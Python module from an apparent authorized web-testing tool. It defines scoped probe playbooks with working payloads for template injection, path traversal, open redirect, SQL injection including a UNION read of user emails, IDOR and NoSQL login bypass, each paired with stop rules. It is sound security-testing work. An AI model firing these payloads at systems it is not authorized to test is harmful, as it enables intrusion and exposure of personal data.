"""Vetted probe sequences an agent can run against an asset it is allowed to test.

A playbook is data, never code. Security Valley does not run one and does not send it
anywhere: the agent that asked for it sends the requests itself, from its own machine,
against the single target it was given. The library below is fixed in this repository,
so nothing a target answers can add a step, change an oracle or widen the scope.

Each step becomes a ReplayCheck, the same shape the retest tool hands out, so a step
that confirms something can be saved as a finding's proof without being rewritten.
"""

from dataclasses import dataclass
from urllib.parse import urlsplit

from .models import ReplayCheck
from .redact import redact
from .replay import SAFE_METHODS


@dataclass(frozen=True)
class Step:
    """One request, written as what to append to an endpoint the agent picked."""

    purpose: str
    payload: str
    proof: str
    confirms: str
    method: str = "GET"
    body: str | None = None

    def check(self, endpoint: str) -> ReplayCheck:
        """The request itself, once the agent has said where to send it."""
        return ReplayCheck(
            method=self.method,
            path=endpoint + self.payload,
            body=self.body,
            expect_contains=self.proof,
        )


@dataclass(frozen=True)
class Playbook:
    """A short, ordered set of requests for one weakness class."""

    name: str
    title: str
    category: str
    severity: str
    applies_to: str
    steps: tuple[Step, ...]
    stop_rules: tuple[str, ...]


# The oracles below are chosen so that a fixed route answers 200, 400 or 403 rather than
# 404 or 5xx, which prove nothing, and so that no oracle looks like a secret: redact()
# rewrites anything that does, and a rewritten oracle would never match again.
PLAYBOOKS: tuple[Playbook, ...] = (
    Playbook(
        name="template-injection",
        title="Server-side template injection",
        category="ssti",
        severity="high",
        applies_to="A parameter whose value is shown back inside a page: messages, names, "
        "greetings, gift cards, email previews. Point it at the parameter, as /card?msg=",
        steps=(
            Step(
                "See the value come back unchanged, so a later change means something.",
                "svprobe",
                "svprobe",
                "The parameter is reflected, so it is worth testing.",
            ),
            Step(
                "Ask the template to do arithmetic that no echo could do.",
                "%7B%7B1337*1001%7D%7D",
                "1338337",
                "The server evaluated the expression: the value reaches a template engine.",
            ),
            Step(
                "Try the other common syntax before deciding which engine it is.",
                "%24%7B1337*1001%7D",
                "1338337",
                "An expression language evaluated it, so report the syntax that worked.",
            ),
        ),
        stop_rules=(
            "Arithmetic is enough to confirm it. Stop there and report.",
            "Do not read files, list the environment or run commands to show impact.",
            "If only the braces come back, the output is escaped and there is no finding.",
        ),
    ),
    Playbook(
        name="path-traversal",
        title="Path traversal in a file parameter",
        category="path-traversal",
        severity="high",
        applies_to="A parameter naming a file to read, download, include or render, "
        "as /files?name=",
        steps=(
            Step(
                "Read a file the route is meant to serve, as the baseline.",
                "logo.txt",
                "Para Shop",
                "The route serves files, so the parameter is a file name.",
            ),
            Step(
                "Step one directory up, the plainest form first.",
                "..%2Fconfig%2Fshop.env",
                "internal config",
                "The name was not confined to its own directory.",
            ),
            Step(
                "Try the same thing encoded, in case only the literal dots are filtered.",
                "..%252Fconfig%252Fshop.env",
                "internal config",
                "Decoding happens after the check, so the filter can be stepped around.",
            ),
        ),
        stop_rules=(
            "One file outside the intended directory confirms it. Do not walk the disk.",
            "Never fetch /etc/shadow, private keys or anything whose contents are a secret.",
            "A 404 proves nothing: the file may simply not be there.",
        ),
    ),
    Playbook(
        name="open-redirect",
        title="Open redirect in a continue parameter",
        category="open-redirect",
        severity="medium",
        applies_to="A parameter holding where to go next: next, return, redirect, continue, "
        "url, back. Common right after sign-in, as /go?next=",
        steps=(
            Step(
                "Confirm the parameter steers the redirect at all.",
                "%2Faccount",
                "/account",
                "The destination comes from the parameter.",
            ),
            Step(
                "Point it at a domain the site does not own.",
                "https%3A%2F%2Fexample.invalid%2F",
                'href="https://example.invalid/"',
                "An off-site address was accepted: the redirect is open.",
            ),
            Step(
                "Try a scheme-relative address, which some checks miss.",
                "%2F%2Fexample.invalid",
                "//example.invalid",
                "The host is attacker-chosen even though the value starts with a slash.",
            ),
        ),
        stop_rules=(
            "Use example.invalid. It can never belong to anyone.",
            "Do not chain this into a phishing page or a real OAuth flow.",
        ),
    ),
    Playbook(
        name="sql-injection",
        title="SQL injection in a search or filter parameter",
        category="sql-injection",
        severity="critical",
        applies_to="A parameter that search, filter or lookup results depend on, as /search?q=",
        steps=(
            Step(
                "Break the quoting and see whether the error comes from the database.",
                "%27",
                "SQL",
                "The value reaches the query unquoted.",
            ),
            Step(
                "Make the condition always true and watch the result set grow.",
                "%27%20OR%201%3D1--",
                "Jute bag",
                "The condition was changed, so the value is part of the query.",
            ),
            Step(
                "Read one column from another table to show how far it reaches.",
                "%27%20UNION%20SELECT%20email%2C%20role%20FROM%20users--",
                "@shop.test",
                "Data outside the intended table is readable.",
            ),
        ),
        stop_rules=(
            "One row from one other table is enough. Do not dump the database.",
            "Never read a password or token column, even to prove the point.",
            "Do not use time-based payloads that keep a connection busy.",
        ),
    ),
    Playbook(
        name="idor",
        title="Object reference with no ownership check",
        category="idor",
        severity="high",
        applies_to="A path or parameter carrying one person's record, as /orders/ or /invoice?id=",
        steps=(
            Step(
                "Read the record that belongs to the tester, as the baseline.",
                "1",
                "asha@shop.test",
                "The route returns a record for an id.",
            ),
            Step(
                "Ask for the neighbouring id, which belongs to someone else.",
                "2",
                "ravi@shop.test",
                "Another person's record came back with no ownership check.",
            ),
        ),
        stop_rules=(
            "Two records are enough: the tester's own and one neighbour.",
            "Do not enumerate the range, and do not keep what another person's record held.",
            "Report the ids as a pattern, never the personal data inside them.",
        ),
    ),
    Playbook(
        name="nosql-injection",
        title="Operator injection in a JSON login or filter",
        category="nosql-injection",
        severity="critical",
        applies_to="A JSON endpoint whose values become a query object: document-database "
        "logins, filters and search bodies. Point it at the path, as /api/login",
        steps=(
            Step(
                "Send the normal shape first, so the refusal is the baseline.",
                "",
                "wrong",
                "The endpoint takes JSON and refuses a wrong value.",
                method="POST",
                body='{"email": "asha@shop.test", "password": "wrong-on-purpose"}',
            ),
            Step(
                "Replace the value with an operator object instead of a string.",
                "",
                "signed_in",
                "An operator was accepted where a value belongs: the filter can be rewritten.",
                method="POST",
                body='{"email": "asha@shop.test", "password": {"$ne": null}}',
            ),
        ),
        stop_rules=(
            "Use an account the tester owns. Never sign in as anyone else.",
            "A true and false pair is the proof. Do not read other people's records.",
            "No $where loops, and no regexes walked character by character.",
        ),
    ),
)

_BY_NAME = {playbook.name: playbook for playbook in PLAYBOOKS}


def names() -> list[str]:
    """Every playbook this build offers."""
    return [playbook.name for playbook in PLAYBOOKS]


def get(name: str) -> Playbook:
    """One playbook by name. An unknown name is refused, never guessed."""
    try:
        return _BY_NAME[name]
    except KeyError:
        raise ValueError(f"No playbook named {name!r}. There is: {', '.join(names())}.") from None


def as_steps(playbook: Playbook, endpoint: str) -> list[dict[str, object]]:
    """The playbook as plain data, with a warning on any request that may change data.

    The endpoint comes from the agent, so it is held to the same rule as a saved proof:
    a path on the target and nothing else.
    """
    parts = urlsplit(endpoint)
    if parts.scheme or parts.netloc or not endpoint.startswith("/") or endpoint.startswith("//"):
        # "//host" is a path by the letter and another server in practice.
        raise ValueError("endpoint must be a path on the target, such as /search?q=")
    out: list[dict[str, object]] = []
    for number, step in enumerate(playbook.steps, start=1):
        check = step.check(endpoint)
        sending: dict[str, object] = {
            "step": number,
            "purpose": step.purpose,
            "request": check.model_dump(exclude_none=True),
            "confirms": step.confirms,
        }
        if check.method not in SAFE_METHODS:
            sending["warning"] = (
                f"{check.method} may change data on the target. Ask the person first."
            )
        out.append(sending)
    return out


def oracle_survives_redaction(step: Step) -> bool:
    """Whether a step's oracle would still match after redact() runs on a saved proof."""
    return redact(step.proof) == step.proof
